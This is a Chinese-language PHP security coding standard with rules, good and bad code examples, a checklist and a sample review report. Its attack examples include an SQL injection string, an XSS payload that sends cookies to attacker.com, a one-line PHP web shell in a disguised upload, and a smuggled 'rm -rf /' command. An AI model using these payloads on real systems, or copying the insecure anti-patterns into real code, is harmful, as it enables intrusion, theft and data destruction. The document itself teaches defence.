# PHP 安全规范

## PHP-SEC-001: SQL 注入防护

**规则描述**: 必须使用参数化查询或 ORM 防止 SQL 注入,禁止直接拼接 SQL 语句。

**检查要点**:
- ❌ 使用字符串拼接构造 SQL
- ❌ 直接将用户输入插入 SQL
- ❌ 使用 `mysqli_query` 未使用预处理
- ✅ 使用 PDO 预处理语句
- ✅ 使用 ORM (Eloquent, Doctrine)
- ✅ 使用查询构造器

**严重级别**: 🔴 Critical (高危安全漏洞)

**正例**:
```php
// ✅ 使用 Eloquent ORM
$users = User::where('email', $email)->get();

// ✅ 使用查询构造器
$users = DB::table('users')
    ->where('email', $email)
    ->where('status', $status)
    ->get();

// ✅ 使用 PDO 预处理
$stmt = $pdo->prepare('SELECT * FROM users WHERE email = :email');
$stmt->execute(['email' => $email]);
$users = $stmt->fetchAll();
```

**反例**:
```php
// ❌ 字符串拼接,存在 SQL 注入风险
$email = $_POST['email'];
$query = "SELECT * FROM users WHERE email = '$email'";
$result = mysqli_query($conn, $query);

// ❌ 即使转义也不推荐
$email = mysqli_real_escape_string($conn, $_POST['email']);
$query = "SELECT * FROM users WHERE email = '$email'";
```

**攻击示例**:
```
email=' OR '1'='1
结果 SQL: SELECT * FROM users WHERE email = '' OR '1'='1'
→ 返回所有用户数据
```

---

## PHP-SEC-002: XSS 防护

**规则描述**: 所有输出到 HTML 的数据必须进行转义,防止跨站脚本攻击。

**检查要点**:
- ❌ 直接输出用户输入 `echo $_POST['name']`
- ❌ 使用 `{!! $var !!}` 输出未转义内容
- ✅ 使用 `htmlspecialchars()` 转义
- ✅ 使用 Blade 的 `{{ $var }}` 自动转义
- ✅ 使用 `e()` 辅助函数

**严重级别**: 🔴 Critical (高危安全漏洞)

**正例**:
```php
// ✅ 使用 Blade 自动转义
<div>{{ $user->name }}</div>

// ✅ 使用 htmlspecialchars
echo htmlspecialchars($user->name, ENT_QUOTES, 'UTF-8');

// ✅ 使用 e() 辅助函数
echo e($user->name);

// ✅ 对 JSON 输出也要转义
<script>
    var userData = @json($user);
</script>
```

**反例**:
```php
// ❌ 直接输出,存在 XSS 风险
<div><?= $_POST['comment'] ?></div>

// ❌ 使用 Blade 未转义输出
<div>{!! $user->bio !!}</div>

// ❌ JavaScript 中直接输出
<script>
    var username = "<?= $username ?>"; // XSS 风险
</script>
```

**攻击示例**:
```html
comment=<script>document.location='http://attacker.com?cookie='+document.cookie</script>
→ 窃取用户 Cookie
```

---

## PHP-SEC-003: CSRF 防护

**规则描述**: 所有修改数据的请求必须包含 CSRF Token 验证。

**检查要点**:
- ❌ POST/PUT/DELETE 请求未验证 CSRF Token
- ❌ 使用 GET 请求修改数据
- ✅ 表单包含 `@csrf` 指令
- ✅ AJAX 请求包含 CSRF Token
- ✅ 使用 POST/PUT/DELETE 进行数据修改

**严重级别**: 🔴 Critical

**正例**:
```php
// ✅ Blade 表单包含 CSRF Token
<form method="POST" action="/users">
    @csrf
    <input type="text" name="name">
    <button type="submit">提交</button>
</form>

// ✅ AJAX 请求包含 CSRF Token
$.ajax({
    url: '/api/users',
    method: 'POST',
    data: { name: 'John' },
    headers: {
        'X-CSRF-TOKEN': $('meta[name="csrf-token"]').attr('content')
    }
});

// ✅ 控制器自动验证 CSRF (Laravel 默认)
public function store(Request $request)
{
    // CSRF Token 已自动验证
    User::create($request->all());
}
```

**反例**:
```php
// ❌ 使用 GET 请求删除数据
<a href="/users/{{ $user->id }}/delete">删除</a>

// ❌ 表单未包含 CSRF Token
<form method="POST" action="/users">
    <input type="text" name="name">
    <button type="submit">提交</button>
</form>

// ❌ AJAX 请求未包含 CSRF Token
$.post('/api/users', { name: 'John' });
```

---

## PHP-SEC-004: 文件上传安全

**规则描述**: 文件上传必须验证文件类型、大小、内容,避免恶意文件上传。

**检查要点**:
- ❌ 只验证文件扩展名
- ❌ 未限制文件大小
- ❌ 未验证文件内容
- ❌ 文件保存在可执行目录
- ✅ 验证 MIME 类型
- ✅ 验证文件内容 (magic bytes)
- ✅ 限制文件大小
- ✅ 重命名文件
- ✅ 保存在非可执行目录

**严重级别**: 🔴 Critical

**正例**:
```php
// ✅ 完整的文件上传验证
public function upload(Request $request)
{
    $request->validate([
        'file' => [
            'required',
            'file',
            'mimes:jpeg,png,pdf', // MIME 类型验证
            'max:2048' // 2MB 限制
        ]
    ]);
    
    $file = $request->file('file');
    
    // ✅ 验证文件内容 (magic bytes)
    $finfo = finfo_open(FILEINFO_MIME_TYPE);
    $mimeType = finfo_file($finfo, $file->getPathname());
    finfo_close($finfo);
    
    if (!in_array($mimeType, ['image/jpeg', 'image/png', 'application/pdf'], true)) {
        throw new ValidationException('不支持的文件类型');
    }
    
    // ✅ 生成安全的文件名
    $filename = Str::random(40) . '.' . $file->getClientOriginalExtension();
    
    // ✅ 保存到非可执行目录
    $path = $file->storeAs('uploads', $filename, 'public');
    
    return response()->json(['path' => $path]);
}
```

**反例**:
```php
// ❌ 不安全的文件上传
public function upload(Request $request)
{
    $file = $_FILES['file'];
    
    // ❌ 只验证扩展名
    $ext = pathinfo($file['name'], PATHINFO_EXTENSION);
    if ($ext !== 'jpg') {
        die('Only JPG files allowed');
    }
    
    // ❌ 使用原始文件名
    $destination = 'uploads/' . $file['name'];
    
    // ❌ 未验证文件内容,攻击者可以上传 shell.php.jpg
    move_uploaded_file($file['tmp_name'], $destination);
}
```

**攻击示例**:
```php
// 攻击者上传 shell.php.jpg
<?php system($_GET['cmd']); ?>
// 通过 /uploads/shell.php.jpg?cmd=ls 执行命令
```

---

## PHP-SEC-005: 命令注入防护

**规则描述**: 避免执行外部命令,如必须执行,必须严格过滤参数。

**检查要点**:
- ❌ 使用 `exec()`, `shell_exec()`, `system()` 执行用户输入
- ❌ 使用 backticks 执行命令
- ❌ 未转义命令参数
- ✅ 避免执行外部命令
- ✅ 使用白名单验证参数
- ✅ 使用 `escapeshellarg()` 转义参数

**严重级别**: 🔴 Critical

**正例**:
```php
// ✅ 避免执行外部命令,使用 PHP 内置函数
$files = scandir($directory); // 而不是 exec('ls')

// ✅ 如果必须执行,使用白名单验证
$allowedCommands = ['git', 'npm', 'composer'];
if (!in_array($command, $allowedCommands, true)) {
    throw new InvalidArgumentException('不允许的命令');
}

// ✅ 使用 escapeshellarg 转义参数
$filename = escapeshellarg($userInput);
$output = shell_exec("cat $filename");
```

**反例**:
```php
// ❌ 直接执行用户输入
$filename = $_GET['file'];
$output = shell_exec("cat $filename"); // 命令注入风险

// ❌ 使用 backticks
$output = `ls -la $directory`;
```

**攻击示例**:
```
file=test.txt; rm -rf /
结果命令: cat test.txt; rm -rf /
→ 删除服务器所有文件
```

---

## PHP-SEC-006: 敏感信息保护

**规则描述**: 不在代码中硬编码敏感信息,不在日志中记录敏感数据。

**检查要点**:
- ❌ 硬编码数据库密码、API Key
- ❌ 日志中记录密码、token
- ❌ 敏感信息未脱敏展示
- ✅ 使用 `.env` 文件存储配置
- ✅ 敏感信息脱敏展示
- ✅ 日志中不记录敏感数据

**严重级别**: 🔴 Critical

**正例**:
```php
// ✅ 使用环境变量
$apiKey = env('API_KEY');
$dbPassword = env('DB_PASSWORD');

// ✅ 敏感信息脱敏
function maskPhone(string $phone): string
{
    if (strlen($phone) !== 11) {
        return $phone;
    }
    return substr($phone, 0, 3) . '****' . substr($phone, 7);
}

function maskEmail(string $email): string
{
    [$name, $domain] = explode('@', $email);
    $nameLength = strlen($name);
    if ($nameLength <= 2) {
        return $email;
    }
    return substr($name, 0, 2) . '***@' . $domain;
}

// ✅ 日志中不记录敏感信息
Log::info('User login', [
    'user_id' => $user->id,
    'email' => maskEmail($user->email), // 脱敏
    // 不记录密码
]);
```

**反例**:
```php
// ❌ 硬编码敏感信息
$apiKey = '***';
$dbPassword = '***';

// ❌ 未脱敏展示
echo "手机号: " . $user->phone; // 直接显示完整手机号

// ❌ 日志中记录敏感信息
Log::info('User login', [
    'email' => $user->email,
    'password' => $password, // ❌ 记录密码
    'token' => $token // ❌ 记录 token
]);
```

---

## PHP-SEC-007: 会话安全

**规则描述**: 正确配置和管理会话,防止会话劫持和固定。

**检查要点**:
- ❌ 使用默认 session 配置
- ❌ session ID 可预测
- ❌ 登录后未重新生成 session ID
- ✅ 使用 HTTPS
- ✅ 设置 HttpOnly 和 Secure 标志
- ✅ 登录后重新生成 session ID
- ✅ 设置合理的 session 过期时间

**严重级别**: 🔴 Critical

**正例**:
```php
// ✅ 会话配置 (config/session.php)
return [
    'driver' => 'redis',
    'lifetime' => 120, // 2小时
    'expire_on_close' => true,
    'encrypt' => true,
    'secure' => true, // 仅 HTTPS
    'http_only' => true, // 防止 JavaScript 访问
    'same_site' => 'lax', // CSRF 防护
];

// ✅ 登录后重新生成 session ID
public function login(Request $request)
{
    $credentials = $request->only(['email', 'password']);
    
    if (Auth::attempt($credentials)) {
        // ✅ 重新生成 session ID
        $request->session()->regenerate();
        
        return redirect()->intended('dashboard');
    }
    
    return back()->withErrors(['email' => '登录失败']);
}
```

**反例**:
```php
// ❌ 不安全的会话配置
ini_set('session.cookie_httponly', 0); // 允许 JavaScript 访问
ini_set('session.cookie_secure', 0); // 允许 HTTP 传输
session_start();

// ❌ 登录后未重新生成 session ID
if ($this->checkCredentials($email, $password)) {
    $_SESSION['user_id'] = $userId;
    // ❌ 未重新生成 session ID,可能被会话固定攻击
}
```

---

## PHP-SEC-008: 密码存储

**规则描述**: 使用安全的哈希算法存储密码,不使用 MD5 或 SHA-1。

**检查要点**:
- ❌ 使用 MD5 或 SHA-1 哈希密码
- ❌ 未加盐哈希
- ❌ 明文存储密码
- ✅ 使用 `password_hash()` 和 `password_verify()`
- ✅ 使用 bcrypt 或 argon2 算法

**严重级别**: 🔴 Critical

**正例**:
```php
// ✅ 使用 password_hash 存储密码
public function register(Request $request)
{
    $user = User::create([
        'email' => $request->email,
        'password' => bcrypt($request->password), // Laravel 辅助函数
        // 或
        'password' => Hash::make($request->password), // Laravel Facade
    ]);
    
    return $user;
}

// ✅ 使用 password_verify 验证密码
public function login(Request $request)
{
    $user = User::where('email', $request->email)->first();
    
    if ($user && Hash::check($request->password, $user->password)) {
        // 登录成功
        Auth::login($user);
        return redirect()->intended('dashboard');
    }
    
    return back()->withErrors(['email' => '邮箱或密码错误']);
}
```

**反例**:
```php
// ❌ 使用 MD5,不安全
$password = md5($_POST['password']);

// ❌ 使用 SHA-1,不安全
$password = sha1($_POST['password']);

// ❌ 明文存储密码
$user = User::create([
    'email' => $request->email,
    'password' => $request->password, // 明文存储
]);
```

---

## PHP-SEC-009: 引用赋值与内存风险控制

**规则描述**: 对变量、数组元素或对象使用引用 (`&`) 时,必须评估逻辑污染、意外联动修改、内存占用放大等风险。涉及大数组/长生命周期引用时,需要重点关注内存溢出与数据一致性问题。

**检查要点**:
- ❌ 无必要地使用引用赋值 (`$a =& $b`)
- ❌ 在 `foreach` 中使用引用遍历后未 `unset()` 释放引用
- ❌ 对大数组频繁引用传递导致内存峰值异常
- ❌ 引用修改跨作用域变量,引发隐式副作用
- ❌ 函数参数使用 `&` 引用但无必要性说明
- ❌ 混淆对象传递语义与引用传递
- ❌ `array_walk` 回调中引用未释放
- ✅ 仅在性能或语义确有必要时使用引用
- ✅ 引用遍历后及时 `unset($refVar)`
- ✅ 对关键数据结构优先使用不可变拷贝或显式返回值
- ✅ 长生命周期进程关注 `memory_get_peak_usage()` 监控

**严重级别**: 🔴 Critical (可能引发逻辑 bug 和内存问题)

### 场景 1: foreach 引用遍历 (最常见)

**正例**:
```php
$items = [['id' => 1], ['id' => 2]];

foreach ($items as &$_item) {
    $_item['checked'] = true;
}
unset($_item); // 释放引用,避免污染后续变量
```

**反例**:
```php
$items = [['id' => 1], ['id' => 2]];
foreach ($items as &$item) {
    $item['checked'] = true;
}
// 未 unset($item),后续 $item 会继续引用最后一个元素

$last = ['id' => 999];
$item = $last; // 意外覆盖 $items 最后一个元素!
// $items 变为 [['id' => 1, 'checked' => true], ['id' => 999]]
```

### 场景 2: 函数参数引用传递

**规则**: 函数参数使用 `&` 引用必须有充分理由,且在 PHPDoc 中说明副作用。优先使用返回值传递修改后的数据。

**正例**:
```php
// ✅ 优先: 使用返回值,无副作用
function addDiscount(array $order, int $discount): array
{
    $order['discount'] = $discount;
    $order['final_price'] = $order['price'] - $discount;
    return $order;
}

$order = addDiscount($order, 50);
```

**反例**:
```php
// ❌ 引用参数隐式修改调用方数据,调试困难
function addDiscount(array &$order, int $discount): void
{
    $order['discount'] = $discount;
    $order['final_price'] = $order['price'] - $discount;
}

addDiscount($order, 50);
// 调用方不看函数签名无法知道 $order 被修改了
```

### 场景 3: PHP 对象传递语义 (易混淆)

**规则**: PHP 对象默认按 handle (标识符) 传递,修改属性会影响调用方。这与引用传递 (`&`) 不同,但效果类似。审查时需关注对象属性的意外修改。

```php
// ⚠️ 对象属性修改会影响调用方,不需要 &
function setOrderStatus(Order $order, string $status): void
{
    $order->status = $status; // 调用方的 $order 也会被修改
}

$order = new Order();
$order->status = 'pending';
setOrderStatus($order, 'paid');
echo $order->status; // 输出: paid (被修改了)

// ✅ 如果不想影响调用方,使用 clone
function simulateStatusChange(Order $order, string $status): Order
{
    $_copy = clone $order;
    $_copy->status = $status;
    return $_copy;
}
```

### 场景 4: array_walk 引用回调

**正例**:
```php
// ✅ 使用 array_map 返回新数组,避免引用
$prices = array_map(function (array $_item): float {
    return $_item['price'] * $_item['quantity'];
}, $items);
```

**反例**:
```php
// ❌ array_walk 引用修改,副作用隐蔽
array_walk($items, function (&$item) {
    $item['total'] = $item['price'] * $item['quantity'];
});
```

### 场景 5: 大数组引用与内存溢出 (OOM)

**真实事故场景**:
```php
// ❌ 危险: 大数组引用传递 + 循环 clone 导致内存翻倍
function batchProcess(array &$records): void
{
    foreach ($records as &$_record) {
        $_record['snapshot'] = $records; // 每条记录保存整个数组的拷贝!
        // 10万条记录 × 10万条快照 = OOM
    }
    unset($_record);
}

// ✅ 安全: 分批处理 + 及时释放
function batchProcess(array $records): array
{
    $results = [];
    foreach (array_chunk($records, 1000) as $_chunk) {
        foreach ($_chunk as $_record) {
            $_record['processed'] = true;
            $results[] = $_record;
        }
    }
    return $results;
}
```

### 场景 6: 内存调试工具

在长生命周期进程 (队列消费者、定时任务) 中,使用以下方法监控内存:

```php
// ✅ 关键节点插入内存检查
$memBefore = memory_get_usage(true);

// ... 业务处理 ...

$memAfter = memory_get_usage(true);
$memPeak = memory_get_peak_usage(true);

if ($memAfter - $memBefore > 50 * 1024 * 1024) { // 50MB 增量
    Log::warning('内存增量异常', [
        'before' => round($memBefore / 1024 / 1024, 2) . 'MB',
        'after'  => round($memAfter / 1024 / 1024, 2) . 'MB',
        'peak'   => round($memPeak / 1024 / 1024, 2) . 'MB',
    ]);
}
```

---

## PHP 安全检查清单

在代码审查时,按以下清单逐项检查:

### SQL 注入防护
- [ ] 未使用字符串拼接构造 SQL
- [ ] 使用参数化查询或 ORM
- [ ] 动态表名/列名使用白名单

### XSS 防护
- [ ] 所有输出使用转义
- [ ] Blade 使用 `{{ }}` 而非 `{!! !!}`
- [ ] JSON 输出使用 `@json` 指令

### CSRF 防护
- [ ] 表单包含 `@csrf` 指令
- [ ] AJAX 请求包含 CSRF Token
- [ ] 使用 POST/PUT/DELETE 修改数据

### 文件上传安全
- [ ] 验证 MIME 类型
- [ ] 验证文件内容 (magic bytes)
- [ ] 限制文件大小
- [ ] 重命名文件
- [ ] 保存在非可执行目录

### 命令注入防护
- [ ] 避免执行外部命令
- [ ] 使用白名单验证命令
- [ ] 使用 `escapeshellarg()` 转义参数

### 敏感信息保护
- [ ] 未硬编码密钥/密码
- [ ] 敏感信息已脱敏展示
- [ ] 日志中未记录敏感数据

### 会话安全
- [ ] 使用 HTTPS
- [ ] 设置 HttpOnly 和 Secure
- [ ] 登录后重新生成 session ID
- [ ] 合理的过期时间

### 引用与内存安全
- [ ] 引用赋值 (`&`) 使用场景合理
- [ ] `foreach (&$var)` 后执行 `unset($var)`
- [ ] 关注引用导致的隐式数据污染
- [ ] 评估大数组引用带来的内存峰值风险

### 密码存储
- [ ] 使用 bcrypt 或 argon2
- [ ] 使用 `password_hash()`
- [ ] 使用 `password_verify()`

---

## 审查报告示例

```markdown
### 违反 PHP-SEC-001: SQL 注入漏洞

**位置**: `app/Http/Controllers/UserController.php:34`

**问题**: 使用字符串拼接构造 SQL 查询,存在 SQL 注入风险。

**当前代码**:
```php
$email = $request->input('email');
$users = DB::select("SELECT * FROM users WHERE email = '$email'");
```

**风险影响**: 
- 攻击者可以构造恶意 email 参数绕过查询条件
- 示例攻击: `email=' OR '1'='1` 可以查询所有用户
- **严重级别: 🔴 Critical**

**修复建议**:
```php
$email = $request->input('email');
$users = DB::table('users')->where('email', $email)->get();
// 或使用 Eloquent
$users = User::where('email', $email)->get();
```

**参考**: 规则 PHP-SEC-001
```
